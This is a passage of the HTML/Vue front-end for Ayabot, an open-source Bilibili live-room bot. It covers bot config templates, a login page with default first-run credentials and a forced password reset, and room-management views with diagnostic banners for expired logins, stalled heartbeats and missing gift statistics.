        if (c[MARK] !== VER) return { legacy: true, features: clone(c) || {} };
        return {
            legacy: false,
            features: clone(c.features) || {},
            keyword_reply: clone(c.keyword_reply) || null,
            custom_fortunes: clone(c.custom_fortunes) || null,
            cooldown: clone(c.cooldown) || null,
            rate_limit: clone(c.rate_limit) || null,
        };
    }

    // 套用到编辑中的 roomConfig：空段落不覆盖目标房间已有配置（避免空模板清空别人的规则）
    function applyToEditor(roomCfg, tplConfig) {
        var p = unpack(tplConfig);
        var feats = p.features || {};
        var cur = roomCfg.features || (roomCfg.features = {});
        var k;
        for (k in feats) {
            if (!own(feats, k)) continue;
            if (k === 'welcome_templates_for_uids') {
                cur.welcome_templates_for_uids = clone(feats[k]);
                cur.welcome_templates_for_uids_entries = Object.entries(feats[k] || {})
                    .map(function (e) { return { uid: Number(e[0]), template: e[1] }; });
            } else {
                cur[k] = clone(feats[k]);
            }
        }
        if (!p.legacy) {
            if (p.keyword_reply) {
                roomCfg.keyword_reply = clone(p.keyword_reply);
                roomCfg.keyword_reply.rules = (p.keyword_reply.rules || []).map(function (r) {
                    return Object.assign({}, r, {
                        keywordsStr: (r.keywords || []).join(', '),
                        allowedUidsStr: (r.allowed_uids || []).join(', '),
                    });
                });
            }
            if (p.custom_fortunes) roomCfg.custom_fortunes = clone(p.custom_fortunes);
            if (p.cooldown) roomCfg.cooldown = Object.assign({}, roomCfg.cooldown || {}, clone(p.cooldown));
            if (p.rate_limit) roomCfg.rate_limit = Object.assign({}, roomCfg.rate_limit || {}, clone(p.rate_limit));
        }
        return roomCfg;
    }

    // 套用成「保存房间配置」的请求体（新建房间时直接 POST 它）
    function toSaveBody(tplConfig) {
        var p = unpack(tplConfig);
        if (p.legacy) return { features: p.features || {} };
        var body = {};
        if (hasContent(p.features)) body.features = p.features;
        if (p.keyword_reply) body.keyword_reply = p.keyword_reply;
        if (hasContent(p.custom_fortunes)) body.custom_fortunes = p.custom_fortunes;
        if (hasContent(p.cooldown)) body.cooldown = p.cooldown;
        if (hasContent(p.rate_limit)) body.rate_limit = p.rate_limit;
        return body;
    }

    // 模板摘要：列表里显示「N 项功能 · 签文 M 条 · 关键词 K 条」
    function summary(tplConfig) {
        var p = unpack(tplConfig);
        var feats = p.features || {}, nFeat = 0, nF = 0, k;
        for (k in feats) { if (own(feats, k)) nFeat++; }
        var cf = p.custom_fortunes || {};
        for (k in cf) {
            if (!own(cf, k)) continue;
            nF += Array.isArray(cf[k]) ? cf[k].length : (cf[k] ? 1 : 0);
        }
        return {
            features: nFeat,
            fortunes: nF,
            keywords: (p.keyword_reply && p.keyword_reply.rules ? p.keyword_reply.rules.length : 0),
            legacy: p.legacy,
        };
    }

    root.AyabotBotTpl = {
        pack: pack, unpack: unpack, applyToEditor: applyToEditor,
        toSaveBody: toSaveBody, summary: summary, MARK: MARK, VER: VER,
    };
})(window);
</script>
<style>
#app { background: #fff; min-height: 100vh; }
/* Vue 挂载完成前不显示原始模板（{{ }} 裸文本），避免 CDN 慢/失败时闪出一屏乱码 */
[v-cloak] { display: none !important; }
/* ── 礼物卡片（毛玻璃 + 主题色渐变）── */
.bili-card {
    border-radius: 12px;
    padding: 10px 14px;
    display: flex;
    align-items: center;
    gap: 12px;
    color: #fff;
    font-family: "Microsoft YaHei", "PingFang SC", sans-serif;
    box-shadow: 0 3px 10px rgba(0,0,0,0.15);
    margin-bottom: 8px;
    position: relative;
    min-height: 56px;
    border: 1px solid rgba(255,255,255,0.08);
}
/* 毛玻璃：顶部高光 */
.bili-card::after {
    content: '';
    position: absolute;
    top: 0; left: 0; right: 0;
    height: 48%;
    border-radius: 12px 12px 0 0;
    background: linear-gradient(180deg, rgba(255,255,255,0.10) 0%, transparent 100%);
    pointer-events: none;
}
.bili-card > * { position: relative; z-index: 1; }

/* ── 身份底色（半透明主题色 + 毛玻璃质感）── */
.bg-default { background: linear-gradient(135deg, #374151 0%, #1f2937 100%); }
.bg-captain { background: linear-gradient(135deg, #1e3a5f 0%, #1a2d4a 100%); }
.bg-commander { background: linear-gradient(135deg, #3b1f6e 0%, #2d1550 100%); }
.bg-governor { background: linear-gradient(135deg, #5c3a0e 0%, #3d2608 100%); }

.avatar-wrap {
    position: relative;
    width: 52px;
    height: 52px;
    flex-shrink: 0;
    display: flex;
    align-items: center;
    justify-content: center;
}
.avatar-wrap img.face {
    width: 44px; height: 44px;
    border-radius: 50%;
    border: 2px solid rgba(255,255,255,0.85);
    object-fit: cover;
    display: block;
    max-width: none !important;
    position: relative;
    z-index: 1;
}
.avatar-wrap img.frame-img {
    position: absolute;
    width: 60px; height: 60px;
    top: -4px; left: -4px;
    pointer-events: none;
    z-index: 2;
    max-width: none !important;
}

/* ── 多列布局（水平可滚动，居中）── */
.capture-grid {
    display: flex;
    gap: 16px;
    align-items: flex-start;
}
.capture-col {
    min-width: 0;
    flex-shrink: 0;
}
.capture-inner {
    display: inline-block;
    margin: 0 auto;
    text-align: left;
}
#capture {
    text-align: center;
}

.gift-icon {
    width: 38px; height: 38px;
    flex-shrink: 0;
    object-fit: contain;
    border-radius: 6px;
}
.gift-value {
    background: rgba(255,255,255,0.2);
    border-radius: 8px;
    padding: 1px 8px;
    font-size: 11px;
    font-weight: 600;
    white-space: nowrap;
    display: inline-block;
    line-height: 1.5;
    vertical-align: middle;
}
.gift-time {
    font-size: 10px;
    color: rgba(255,255,255,0.65);
    white-space: nowrap;
    display: inline-block;
    vertical-align: middle;
}
</style>
</head>
<body class="bg-gray-100 p-2 sm:p-4">
<!-- 前端加载失败时的兜底提示：宁可说清「界面没起来、后台还在跑」，也不要把 {{ }} 裸模板给用户看 -->
<div id="bootfail" style="display:none;max-width:580px;margin:16vh auto;padding:26px 28px;border:1px solid #e5e7eb;border-radius:14px;box-shadow:0 8px 28px rgba(15,23,42,.08);font-family:'Microsoft YaHei','PingFang SC',sans-serif;color:#111827;line-height:1.75">
    <div style="font-size:19px;font-weight:700;margin-bottom:10px">⚠️ 界面资源没能加载出来</div>
    <p style="margin:0 0 10px;color:#374151">页面脚本组件加载失败，所以管理界面显示不出来。<b>机器人和直播间仍在后台正常运行</b>，只是这个网页没起来。</p>
    <p style="margin:0 0 16px;color:#6b7280;font-size:13px">请先刷新重试。如果反复出现，一般是程序目录里的 <code style="background:#f3f4f6;padding:1px 5px;border-radius:4px">app/web/vendor</code> 文件缺失或被安全软件拦截，重新下载最新版即可恢复。</p>
    <button onclick="location.reload()" style="background:#2563eb;color:#fff;border:0;border-radius:9px;padding:9px 20px;font-size:14px;cursor:pointer">刷新重试</button>
</div>
<div id="app" v-cloak class="max-w-6xl mx-auto" style="min-height:80vh;"><!-- 初始白屏防止闪烁 -->

<!-- ══════ 登录页 ══════ -->
<!-- 会话还没确认之前不要闪一下登录框（HttpOnly cookie 没法用 JS 判断） -->
<div v-if="!loggedIn && !bootChecked" class="flex items-center justify-center min-h-[80vh] px-4">
    <div class="bg-white p-6 rounded-xl shadow-md w-full max-w-sm text-center text-sm text-gray-500">正在检查登录状态…</div>
</div>
<div v-else-if="!loggedIn" class="flex items-center justify-center min-h-[80vh] px-4">
    <div class="bg-white p-6 sm:p-8 rounded-xl shadow-md w-full max-w-sm">
        <h1 class="text-xl font-bold text-center text-blue-600 mb-6 flex items-center justify-center gap-2"><img src="/icon-192.png" alt="" class="w-7 h-7 rounded-lg">Ayabot 管理后台</h1>
        <div class="space-y-4">
            <input v-model="loginUser" placeholder="账号" class="border p-2 rounded w-full text-sm" @keyup.enter="doLogin">
            <input v-model="loginPass" type="password" placeholder="密码" class="border p-2 rounded w-full text-sm" @keyup.enter="doLogin">
            <div v-if="loginErr" class="text-red-500 text-sm">{{ loginErr }}</div>
            <button @click="doLogin" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded w-full">登录</button>
            <div class="mt-3 text-xs text-center text-amber-700 bg-amber-50 rounded p-2 border border-amber-200 leading-relaxed">
                初始账号: <strong>ayabot</strong>&nbsp;&nbsp;密码: <strong>123456</strong><br>
                <span class="text-gray-500">（首次登录请修改密码）</span>
            </div>
        </div>
        <div class="mt-5 pt-4 border-t border-gray-100 text-center">
            <p class="text-xs text-gray-400">
                <a href="https://github.com/yujianke100/ayabot" target="_blank" class="text-blue-500 hover:underline">⭐ GitHub</a>
                <span class="mx-1">·</span>
                <span class="text-red-500 font-bold">完全免费</span> · 开源
                <span class="block mt-1">Ayabot __AYABOT_VERSION__</span>
            </p>
        </div>
    </div>
</div>

<!-- ══════ 主界面 ══════ -->
<div v-if="loggedIn">
<!-- 会话过期横幅：任何一个接口回 401 就出现（见 setup 里的 window.fetch 包装）。
     只提示、不切页面 —— 用户可能正在编辑配置，一页切走等于把内容全丢了。 -->
<div v-if="sessionExpired" class="mb-3 sm:mb-4 flex flex-wrap items-center gap-2 rounded-xl border border-red-200 bg-red-50 px-3 py-2.5 text-sm text-red-700">
    <span class="font-bold">🔒 登录已过期</span>
    <span class="flex-1 min-w-0">后台会话失效了，页面上的数据不会再自动更新。请重新登录后继续操作（房间机器人在后台照常运行）。</span>
    <button @click="reloginNow()" class="flex-shrink-0 rounded-lg bg-red-500 px-3 py-1.5 text-white hover:bg-red-600">重新登录</button>
</div>
<header class="mb-4 sm:mb-6 flex flex-wrap items-center bg-white p-3 sm:p-4 rounded-xl shadow-sm gap-2">
    <h1 class="text-base sm:text-xl font-bold text-blue-600 flex-shrink-0 flex items-center gap-1.5"><img src="/icon-192.png" alt="Ayabot" class="w-5 h-5 sm:w-6 sm:h-6 rounded-md flex-shrink-0">Ayabot</h1>
    <div class="flex-1 min-w-0"></div>
    <div class="flex items-center gap-2 text-xs sm:text-sm sm:order-none order-last w-full sm:w-auto mt-1.5 sm:mt-0
                pt-1.5 sm:pt-0 border-t border-gray-100 sm:border-0 sm:justify-end mr-0 sm:mr-2">
        <button @click="tab='rooms'" :class="tab==='rooms'?'text-blue-600 font-bold border-b-2 border-blue-600':''" class="whitespace-nowrap px-1.5 py-1.5 sm:px-0 sm:py-0">🏠 房间管理</button>
        <button v-if="userRole === 'admin'" @click="tab='global'" :class="tab==='global'?'text-blue-600 font-bold border-b-2 border-blue-600':''" class="whitespace-nowrap px-1.5 py-1.5 sm:px-0 sm:py-0">⚙️ 全局配置</button>
        <button v-if="userRole === 'admin'" @click="tab='users'" :class="tab==='users'?'text-blue-600 font-bold border-b-2 border-blue-600':''" class="whitespace-nowrap px-1.5 py-1.5 sm:px-0 sm:py-0">👥 用户管理</button>
        <button @click="tab='help'"  :class="tab==='help' ?'text-blue-600 font-bold border-b-2 border-blue-600':''" class="whitespace-nowrap px-1.5 py-1.5 sm:px-0 sm:py-0">帮助</button>
    </div>
    <!-- 新版本提醒（启动静默检查到更新，管理员可见） -->
    <button v-if="updateNotice && userRole === 'admin'" @click="openUpdateNotice()"
            class="flex-shrink-0 flex items-center gap-1 bg-amber-50 hover:bg-amber-100 border border-amber-200
                   text-amber-700 px-2 py-1 rounded-lg text-xs whitespace-nowrap mr-1"
            :title="'发现新版本 ' + updateNotice + '，点击查看'">
        <span class="relative flex h-2 w-2">
            <span class="animate-ping absolute inline-flex h-full w-full rounded-full bg-amber-400 opacity-75"></span>
            <span class="relative inline-flex rounded-full h-2 w-2 bg-amber-500"></span>
        </span>
        <span class="hidden sm:inline">新版本 {{ updateNotice }}</span>
        <span class="sm:hidden">🎁</span>
    </button>
    <div class="relative flex-shrink-0">
        <button @click="showUserMenu = !showUserMenu" class="text-gray-600 hover:text-gray-800 border rounded px-2 py-1 text-xs whitespace-nowrap">
            {{ loginUser }} ▾
        </button>
        <div v-if="showUserMenu" class="absolute right-0 top-full mt-1 bg-white border rounded-xl shadow-lg w-44 text-sm overflow-hidden z-[100]" @click.stop>
            <div class="px-4 py-2.5 border-b text-xs text-gray-400 font-medium truncate">{{ loginUser }}</div>
            <button @click="openChangePwd(); showUserMenu=false" class="block w-full text-left px-4 py-2.5 hover:bg-gray-50 border-b">🔑 修改密码</button>
            <button @click="doLogout" class="block w-full text-left px-4 py-2.5 hover:bg-gray-50 text-red-500">退出登录</button>
        </div>
    </div>
</header>

<style>
.no-scrollbar::-webkit-scrollbar { display: none; }
.no-scrollbar { -ms-overflow-style: none; scrollbar-width: none; }
</style>

<!-- ══════ 修改密码弹窗 ══════ -->
<div v-if="showChangePwd" class="fixed inset-0 bg-black/40 flex items-center justify-center z-50" :style="mustResetPwd ? 'backdrop-filter:blur(4px);' : ''" @mousedown.self="mustResetPwd || (showChangePwd = false)">
    <div class="bg-white p-6 rounded-xl shadow-lg w-80" @click.stop>
        <h3 class="font-bold text-lg mb-4">🔑 {{ mustResetPwd ? '⚠️ 首次登录请重置密码' : '修改密码' }}</h3>
        <div class="space-y-3">
            <label class="text-xs text-gray-500 block">用户名
                <input type="text" v-model="changePwdNewUser" placeholder="用户名" class="border p-2 rounded w-full text-sm" :disabled="changingPwd">
                <span class="text-gray-400" v-if="mustResetPwd">可修改为你想要的用户名</span>
            </label>
            <input type="password" id="inpOldPwd" v-model="changePwdOld" placeholder="当前密码" class="border p-2 rounded w-full text-sm" :disabled="mustResetPwd || changingPwd">
            <input type="password" id="inpNewPwd" v-model="changePwdNew" placeholder="新密码（至少4位）" class="border p-2 rounded w-full text-sm" :disabled="changingPwd">
            <input type="password" id="inpCfmPwd" v-model="changePwdConfirm" placeholder="再次输入新密码" class="border p-2 rounded w-full text-sm" :disabled="changingPwd" @keyup.enter="doChangePwd">
            <div v-if="changePwdMsg" class="text-sm" :class="changePwdOk ? 'text-green-600' : 'text-red-500'">{{ changePwdMsg }}</div>
            <div class="flex gap-2">
                <button @click="doChangePwd" :disabled="changingPwd" class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm flex-1" :class="{'opacity-50 cursor-not-allowed': changingPwd}">确认</button>
                <button v-if="!mustResetPwd" @click="showChangePwd = false" :disabled="changingPwd" class="bg-gray-200 hover:bg-gray-300 px-4 py-2 rounded text-sm" :class="{'opacity-50 cursor-not-allowed': changingPwd}">取消</button>
            </div>
        </div>
    </div>
</div>

<!-- ══════ 房间管理 ══════ -->
<div v-if="tab==='rooms'" class="max-w-5xl mx-auto">

    <!-- ── 房间列表 ── -->
    <div v-if="!selectedRoom">
        <div class="bg-white p-4 sm:p-6 rounded-xl shadow-sm space-y-4">
            <div class="flex items-center justify-between flex-wrap gap-2">
                <h2 class="text-lg font-bold">🏠 房间管理</h2>
                <button v-show="userRole === 'admin'" @click="toggleCreateRoom"
                        class="bg-green-500 hover:bg-green-600 text-white px-3 sm:px-4 py-2 rounded text-xs sm:text-sm">
                    {{ showCreateRoom ? '取消' : '➕ 新建房间' }}
                </button>
            </div>

            <!-- 新建表单 -->
            <div v-if="showCreateRoom" class="border rounded-lg p-4 bg-gray-50 space-y-3">
                <h3 class="text-sm font-bold">新建直播间</h3>
                <div class="grid grid-cols-1 sm:grid-cols-2 gap-3">
                    <label class="text-xs text-gray-500">主播 UID
                        <input type="number" v-model.number="newRoomUid" placeholder="B站 主播 UID"
                               class="border p-2 rounded w-full text-sm mt-1">
                        <span v-if="newRoomAnchorName" class="text-[11px]" :class="newRoomAnchorName.startsWith('(') ? 'text-yellow-500' : 'text-green-600'">
                            👤 {{ newRoomAnchorName }}
                        </span>
                    </label>
                    <label class="text-xs text-gray-500">直播间名称
                        <input type="text" v-model="newRoomName" placeholder="留空则使用主播用户名" class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">直播间号
                        <input type="number" v-model.number="newRoomDisplayId" placeholder="B站 直播间号，如 1946287911"
                               class="border p-2 rounded w-full text-sm mt-1">
                    </label>
                    <label class="text-xs text-gray-500">关联 B站 账号
                        <select v-model="newRoomAccount" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="">暂不关联</option>
                            <option v-for="a in accounts" :key="a.uid" :value="a.uid">{{ a.nickname || 'UID:'+a.uid }}</option>
                        </select>
                    </label>
                    <label class="text-xs text-gray-500">AI回复模板
                        <select v-model="newRoomLlmTemplate" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="">默认（无模板）</option>
                            <option v-for="t in llmTemplates" :key="t.name" :value="t.name">{{ t.name }}</option>
                        </select>
                    </label>
                    <label class="text-xs text-gray-500">机器人配置模板
                        <select v-model="newRoomBotTemplate" class="border p-2 rounded w-full text-sm mt-1">
                            <option value="">默认（无模板）</option>
                            <option v-for="t in botTemplates" :key="t.name" :value="t.name">{{ t.name }}</option>
                        </select>
                    </label>
                </div>
                <div class="flex gap-2">
                    <button @click="createRoom" :disabled="creatingRoom"
                            class="bg-blue-500 hover:bg-blue-600 text-white px-4 py-2 rounded text-sm">
                        {{ creatingRoom ? '创建中...' : '创建' }}
                    </button>
                    <div v-if="createRoomMsg" class="text-sm" :class="createRoomOk ? 'text-green-600' : 'text-red-500'">
                        {{ createRoomMsg }}
                    </div>
                </div>
            </div>

            <!-- 房间卡片列表 -->
            <div v-if="!rooms || rooms.length === 0" class="text-sm text-gray-400 text-center py-8">
                <template v-if="userRole === 'admin'">暂无房间。点击「新建房间」添加。</template>
                <template v-else>暂无可用房间。</template>
            </div>
            <div v-for="r in rooms" :key="r.room_id"
                 class="border rounded-lg p-4 flex flex-col sm:flex-row sm:items-center sm:justify-between gap-3 cursor-pointer hover:shadow-md transition"
                 :class="r.status==='running' ? 'border-green-300 bg-green-50' : 'border-gray-200'"
                 @click="selectRoom(r)">
                <div class="flex-1 min-w-0">
                    <div class="flex items-center gap-2 flex-wrap">
                        <span class="w-2 h-2 rounded-full inline-block shrink-0"
                              :class="r.status==='running' ? 'bg-green-500' : 'bg-gray-400'"></span>
                        <span class="font-bold text-sm">{{ r.room_name || ('#'+r.room_id) }}</span>
                        <span v-if="r.room_name" class="text-xs text-gray-400">#{{ r.room_id }}</span>
                        <span class="text-xs text-gray-400 ml-1 break-all">UID: {{ r.anchor_uid }}</span>
                    </div>
                    <div class="text-xs text-gray-500 mt-1 flex gap-3 flex-wrap items-center">
                        <span>状态: {{ r.status === 'running' ? '🟢 运行中' : '⏹️ 已停止' }}</span>
                        <!-- status_note 以前算出来但从来没渲染过：
                             「等待重新登录 / 心跳停了 / 连接不正常 / 部分功能停摆」
                             四种情况用户在卡片上完全看不出来 -->
                        <span v-if="r.status_note" class="px-2 py-0.5 rounded bg-orange-100 text-orange-700">
                            {{ r.status_note }}
                        </span>
                        <span v-if="r.account_nick">账号: {{ r.account_nick }}</span>
                        <span v-if="r.auth_status === 'needs_login'"
                              class="px-2 py-0.5 rounded bg-red-100 text-red-600 font-medium">
                            ⚠️ 登录已失效，需重新扫码
                        </span>
                        <span v-else-if="r.recent_crash"
                              class="px-2 py-0.5 rounded bg-yellow-100 text-yellow-700">
                            ⚠️ 刚发生异常退出（已自动恢复）
                        </span>
                        <!-- 「汇总比明细少了一大截」必须写在卡片上：
                             用户看到的**所有**月度数字都来自汇总表，而汇总可能早就
                             漏写了一段（真实库实测少 100 个事件 / 599 件礼物）。
                             以前界面上毫无痕迹，用户只会说「统计功能坏了」。 -->
                        <span v-if="r.stats_drift"
                              class="px-2 py-0.5 rounded bg-amber-100 text-amber-700">
                            📉 统计汇总少记了
                            {{ r.stats_drift.gift_missing_items > 0
                                 ? r.stats_drift.gift_missing_items + ' 件'
                                 : (r.stats_drift.gift_missing_events || '') + ' 条' }}（可修复）
                        </span>
                    </div>
                </div>
                <div class="flex gap-2 items-center flex-wrap sm:flex-nowrap shrink-0" @click.stop>
                    <button v-if="r.status !== 'running'"
                            @click="startRoom(r.room_id)"
                            :disabled="startingRooms.has(r.room_id)"
                            class="bg-green-500 hover:bg-green-600 disabled:bg-green-300 text-white px-4 py-2 sm:py-1 rounded text-xs whitespace-nowrap"
                            v-show="userRole === 'admin'">{{ startingRooms.has(r.room_id) ? '启动中...' : '启动' }}</button>
                    <button v-if="r.status === 'running'"
                            @click="stopRoom(r.room_id)"
                            class="bg-yellow-500 hover:bg-yellow-600 text-white px-4 py-2 sm:py-1 rounded text-xs whitespace-nowrap"
                            v-show="userRole === 'admin'">停止</button>
                    <button @click="deleteRoom(r.room_id, r.room_id)"
                            class="bg-red-100 hover:bg-red-200 text-red-600 px-4 py-2 sm:py-1 rounded text-xs font-medium whitespace-nowrap"
                            v-show="userRole === 'admin'">删除</button>
                </div>
            </div>
        </div>
    </div>

    <!-- ── 房间详情 ── -->
    <div v-else>
        <div class="mb-3 sm:mb-4">
            <button @click="goBackRoomList()"
                    class="text-blue-500 hover:text-blue-700 text-sm inline-flex items-center gap-1 px-2 py-2 -ml-2 rounded-lg active:bg-blue-50">&larr; 返回房间列表</button>
        </div>

        <!-- 登录失效引导（凭证不可用时引导重新扫码，而不是报错） -->
        <div v-if="selectedRoom && selectedRoom.auth_status === 'needs_login'"
             class="bg-red-50 border border-red-200 rounded-xl p-4 mb-4 flex items-start gap-3">
            <div class="text-2xl">⚠️</div>
            <div class="flex-1">
                <div class="font-bold text-red-700 text-sm">
                    <template v-if="!selectedRoom.account_uid">这个房间还没关联 B站 账号</template>
                    <template v-else>B站 登录凭证已失效，机器人需要重新登录才能发弹幕/统计礼物</template>
                </div>
                <div class="text-xs text-red-600 mt-1">
                    <!-- 未关联账号时，`auth_reason` 是「未找到 B站 登录凭证」——
                         照着它去扫码会一直循环：扫码写的是账号目录下的凭据，
                         而没绑定账号的房间根本不读那里。必须先把真正要做的
                         那一步说出来。 -->
                    <template v-if="!selectedRoom.account_uid">
                        房间的 B站 账号是空的，机器人不知道该用哪个账号，所以读不到任何凭据。
                        请先在下方「B站 账号」里选一个账号（只有一个账号时会自动沿用）。
                    </template>
                    <template v-else>{{ selectedRoom.auth_reason || 'Cookie 已过期或被踢下线' }}</template>
                </div>
                <div class="text-xs text-gray-600 mt-1">
                    <template v-if="!selectedRoom.account_uid">
                        还没有账号？先在「用户管理 → B站账号」扫码登录，然后回到这个房间选上它。
                    </template>
                    <template v-else>机器人进程保持运行中，扫码登录成功后会自动恢复，无需重启房间。</template>
                </div>
            </div>
            <button @click="goRelogin()"
                    class="bg-red-600 hover:bg-red-700 text-white px-3 py-1.5 rounded text-xs whitespace-nowrap">
                📱 去扫码登录
            </button>
        </div>

        <!-- 礼物统计记不上（收到事件但一条都没入库，或解码失败） -->
        <div v-if="selectedRoom && selectedRoom.gift_issue"
             class="bg-red-50 border border-red-200 rounded-xl p-3 mb-4 text-xs text-red-800">
            <div class="font-bold">⚠️ 收到礼物但没能记进统计（所以排行/统计会是 0）</div>
            <div class="mt-1">
                收到 <strong>{{ selectedRoom.gift_issue.seen }}</strong> 件，记上
                <strong>{{ selectedRoom.gift_issue.recorded }}</strong> 件；
                其中解码失败 {{ selectedRoom.gift_issue.decode_failed }}、
                缺用户信息 {{ selectedRoom.gift_issue.no_uid }}、
                缺昵称 {{ selectedRoom.gift_issue.no_uname }}、
                重复 {{ selectedRoom.gift_issue.dup }}。
            </div>
            <div v-if="selectedRoom.gift_issue.unknown_events && selectedRoom.gift_issue.unknown_events.length"
                 class="mt-1 font-bold">
                收到未识别的礼物类事件：
                {{ selectedRoom.gift_issue.unknown_events.join('、') }}
                —— 很可能 B站 换了这个协议名/字段，请把这一行和房间日志发给作者。
            </div>
            <div v-else class="mt-1">
                <span v-if="selectedRoom.gift_issue.decode_failed">
                    「解码失败」说明 B站换了礼物协议，需要更新软件版本 ——
                    请把这段提示和房间日志发给我。
                </span>
                <span v-else-if="selectedRoom.gift_issue.no_uid">
                    缺用户信息通常是 B站账号登录态失效，请到「用户管理 → B站账号」重新扫码。
                </span>
                <span v-else>
                    请把这段提示和房间日志发给我，我按计数判断是哪一类丢了。
                </span>
            </div>
        </div>

        <!-- 配置改了但机器人还在用旧设置（WebUI 与机器人两套事实来源） -->
        <div v-if="selectedRoom && selectedRoom.config_drift"
             class="bg-amber-50 border border-amber-200 rounded-xl p-3 mb-4 text-xs text-amber-900">
            <div class="font-bold">⚠️ 配置已修改，但机器人还在用启动时的旧设置</div>
            <div class="mt-1">
                不一致的地方：
                <b v-if="selectedRoom.config_drift.fields.includes('db_path')">数据库路径</b>
                <b v-if="selectedRoom.config_drift.fields.includes('account_uid')">B站账号</b>
                <b v-if="selectedRoom.config_drift.fields.includes('room_display_id')">直播间号</b>
            </div>
            <div class="mt-1">
                <span v-if="selectedRoom.config_drift.fields.includes('db_path')">
                    界面现在读的是<b>新</b>数据库，而机器人还在往<b>旧</b>数据库里记 ——
                    所以这里的统计可能是 0，但机器人其实一直在正常工作。重启后两边才会一致。
                </span>
                <span v-if="selectedRoom.config_drift.fields.includes('room_display_id')">
                    机器人连的还是<b>旧直播间</b>，礼物/弹幕都来自旧的房间。
                </span>
                <span v-if="selectedRoom.config_drift.fields.includes('account_uid')">
                    机器人发弹幕用的还是<b>旧账号</b>。
                </span>
            </div>
            <div class="mt-1">点下面的「重启」即可让新配置生效。</div>
        </div>

        <!-- 心跳自己写失败过（界面看到的是冻结的旧值，用户会以为机器人卡死） -->
        <div v-if="selectedRoom && selectedRoom.heartbeat_write_issue"
             class="bg-amber-50 border border-amber-200 rounded-xl p-3 mb-4 text-xs text-amber-900">
            <div class="font-bold">⚠️ 心跳写入曾经失败</div>
            <div class="mt-1">
                连续失败 <strong>{{ selectedRoom.heartbeat_write_issue.streak }}</strong> 次
                <span v-if="selectedRoom.heartbeat_write_issue.age >= 0">
                    ，最近一次在 {{ selectedRoom.heartbeat_write_issue.age }} 秒前
                </span>。
            </div>
            <div class="mt-1">
                心跳写不进时，上面这些状态数字都会<b>停在旧值</b>，看起来像机器人卡死了。
                常见原因：WebUI 正在读同一个状态文件（Windows 的文件锁），
                或者同一房间跑了不止一个机器人进程。
                机器人已经自己退回「就地写」并会重试，通常几秒内恢复；
                如果这时礼物/弹幕确实没反应，再点「重启」。
            </div>
        </div>

        <!-- ── 「统计是 0，但什么都没丢」的诊断 ──────────────────────────
             gift_issue 只在「收到了但丢了」时出现。用户报「所有统计都是 0」
             最常见的其实是另一种：一件礼物都没收到，或者收到的事件名我们都不认识。
             这两种 gift_seen 都是 0 → gift_issue 永远不成立 → 界面一片正常。
             后端已经用 event_types / last_gift_ts 算出 verdict，这里只负责说人话。 -->
        <div v-if="selectedRoom && selectedRoom.gift_activity && selectedRoom.gift_activity.verdict && !selectedRoom.gift_issue"
             class="bg-amber-50 border border-amber-200 rounded-xl p-3 mb-4 text-xs text-amber-900">
            <div class="font-bold">🔍 统计可能一直是 0：{{ selectedRoom.gift_activity.verdict === 'no_events'
                ? '这个连接还没收到过任何事件' : (selectedRoom.gift_activity.verdict === 'no_gift_events'
                ? '收到了事件，但没有任何礼物类事件' : '已经很久没收到礼物了') }}</div>
            <div class="mt-1" v-if="selectedRoom.gift_activity.verdict === 'no_events'">
                连弹幕/心跳事件都没有 —— 说明<b>弹幕连接没打通</b>，
                而不是「直播间里没人送礼物」。先看下面的「弹幕连接」和凭证状态。
            </div>
            <div class="mt-1" v-else-if="selectedRoom.gift_activity.verdict === 'no_gift_events'">
                收到的事件里没有一种是我们认识的礼物事件 —— 这通常是
                <b>B站 换了礼物事件名或字段</b>的直接证据。请把下面这行事件清单和房间日志发给作者。
            </div>
            <div class="mt-1" v-else>
                最近一次收到礼物在 {{ selectedRoom.gift_activity.last_gift_age_seconds }} 秒前。
                如果此时直播间确实有人在送礼，就是礼物事件没被识别。
            </div>
            <div class="mt-1 text-[11px] text-amber-800">
                最近收到的事件类型：
                <template v-if="selectedRoom.gift_activity.event_types">
                    <span v-for="(n, k) in selectedRoom.gift_activity.event_types" :key="k"
                          class="inline-block mr-2 whitespace-nowrap">
                        <code class="bg-amber-100 px-1 rounded">{{ k }}</code> × {{ n }}
                    </span>
                </template>
                <span v-else>（一个都没有）</span>
            </div>
            <div class="mt-1 text-[11px] text-amber-800">
                最后一条弹幕：
                <span v-if="selectedRoom.gift_activity.last_danmaku_age_seconds >= 0">
                    {{ selectedRoom.gift_activity.last_danmaku_age_seconds }} 秒前
                </span>
                <span v-else>从未收到</span>
                （这一行说明连接本身是活的还是死的）
            </div>
        </div>

        <!-- 写统计失败（礼物/上舰真的丢了，不是「没记上」而是写库报错） -->
        <div v-if="selectedRoom && selectedRoom.stats_issue"
             class="bg-red-50 border border-red-200 rounded-xl p-3 mb-4 text-xs text-red-800">
            <div class="font-bold">⚠️ 有礼物/上舰没能写进统计（写库失败）</div>
            <div class="mt-1">
                已经失败 <strong>{{ selectedRoom.stats_issue.dropped }}</strong> 次
                <span v-if="selectedRoom.stats_issue.age >= 0">
                    ，最近一次在 {{ selectedRoom.stats_issue.age }} 秒前
                </span>
                —— 这些礼物/上舰<strong>不会补记</strong>，明细和排行里都会少。
            </div>
            <div class="mt-1">
                常见原因：磁盘满了、数据目录被设成只读、或同一时间在导入大量历史数据把数据库锁住了。
                到「日志」里搜「写入失败」能看到具体报错。
            </div>
        </div>

        <!-- 心跳停了：页面说「运行中」，实际机器人已经不动了 -->
        <div v-if="selectedRoom && selectedRoom.stale_heartbeat"
             class="bg-red-50 border border-red-200 rounded-xl p-3 mb-4 text-xs text-red-800">
            <div class="font-bold">⚠️ 机器人已经 {{ selectedRoom.stale_heartbeat }} 秒没有写心跳了</div>
            <div class="mt-1">
                界面显示「运行中」是按进程号判断的，但它已经不再干活 ——
                这时<strong>礼物不会统计、弹幕不会回复</strong>。
            </div>
            <div class="mt-1">
                常见原因：被系统挂起、进程号被别的程序复用、或机器人内部卡死。
                点下面的「重启」即可恢复；反复出现请把房间日志发给我。
            </div>
        </div>

        <!-- 查不到直播间状态：和「没开播」在机器人那边都表现为 live=false，
             但后果完全不同 —— 查不到就不知道要不要连弹幕，可能整场都不统计 -->
        <div v-if="selectedRoom && selectedRoom.live_issue"
             class="bg-red-50 border border-red-200 rounded-xl p-3 mb-4 text-xs text-red-800">
